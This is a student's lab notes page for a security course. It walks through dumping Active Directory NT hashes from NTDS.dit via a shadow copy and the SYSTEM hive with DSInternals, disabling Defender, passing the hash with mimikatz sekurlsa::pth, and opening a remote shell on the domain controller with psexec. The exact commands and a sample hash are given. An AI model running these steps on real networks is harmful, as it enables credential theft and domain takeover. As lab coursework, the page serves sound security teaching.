[Back: Windows Auth 4](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-335---Lab-12-4:-Windows-Auth-4)

[Back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC335-F19)

***

[Lab Guide](https://docs.google.com/document/d/1xxK074drHR__iKFafYhnLpVMP4WdIxID8gy5clVXtLs/edit)

**Required Resources**
* https://cyber-web/F19/Class VM's/SEC-335/SEC335_Windows_Server_2016.ova
* Administrator/haxor

Active Directory located in windows/ntds/NTDS.dit

Database, logs, sysvol:
* windows\NTDS (or SYSVOL)

**Setup 2016 Server as Domain Controller**
* Add Roles and Features --> local server --> add ADDS role --> accept defaults
* Promote to domain controller
* add new forest -- name it last name or unique name; accept defaults
* make IE Default Browser
* create domain admin
* few users

                        **

**Join Win10 VM to domain**
* Copy Win10-pro-base from https://cyber-web/F19/Class VM's/SEC-335/
* same network as AD server
* Make AD the DNS server
* Join to domain using new admin account
* reboot and login as domain user

                      **

**Install DSinternal suite of PowerShell Modules on 2016 AD Server**
* From Powershell:
* * Install-Module DSInternals
* reboot Win2016 Server

                          **

**Copy AD Database Files Through a Shadow Volume**
* (Win2016): open CMD as Admin
*  make directory to store files:
* * mkdir c:\extract
* Create shadow volume:
* * vssadmin create shadow /for=c:
* * * record volume number
* Copy ntdis.dit file from shadow volume
* * copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\windows\ntds\ntds.dit c:\Extract\ntds.dit

* get copy of BOOTKEY from registry by copying SYSTEM Hive:
* * reg SAVE HKLM\SYSTEM c:\Extract\sys

                             **

**Extract NT Hashes from ntds.dit**
* In Powershell:
* * cd c:\extract
* * get bootkey, set a variable to store bootkey:
* * * $key=Get-bootkey -SystemHivePath 'c:\extract\SYS'
* * Extract account NT hashes from ntds.dit
* * * Get-ADDBAccount -All -DBPath 'C:\extract\ntds.dit' -BootKey $key
    
                           **

If database is "not clean", do
* esentutl /p .\ntds.dit
* repeat Get-ADDBAccount
* Note NT Hash Values for domain admins and accounts

                          **

**Pass Hash on W10 Domain Client**
* login as domain **admin**
* edit local users and groups
* add a non-admin domain user to the Local Administrators group
* log off and logon with that user
* Download and extract sysinternal pstools
* * https://docs.microsoft.com/en-us/sysinternals/downloads/pstools
* Turn off Defender
* Download and extract mimikats_trunk.zip from 
* * https://github.com/gentilkiwi/mimikatz/releases/tag/2.2.0-20190512
             
                         **

* Test AD access
* * psexec \\dc-server-name ipconfig /all
* * * this fails with access denied

Open powershell as admin
* go to directory with mimikatz.exe and run
* test local admin rights
* * privilege::debug
* * * should be "Privilege 20 OK"

Pass the Hash using pth in mimikatz
* sekurlsa::pth /user:tm3 /domain:testmonkey.local /ntlm:1e7fbfddfc8deb16711d0777c29b7dcd

* * user= a Domain Admin Account

* * domain= your domain name

* * ntlm= the NT Hash of your admin user from GET-ADDBAccount on the AD Server

* From the **new** command prompt, 
* * psexec \\dc-server-name ipconfig /all

Get a command prompt on the DC:
* psexec \\dc-server-name cmd.exe

***

[back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC335-F19)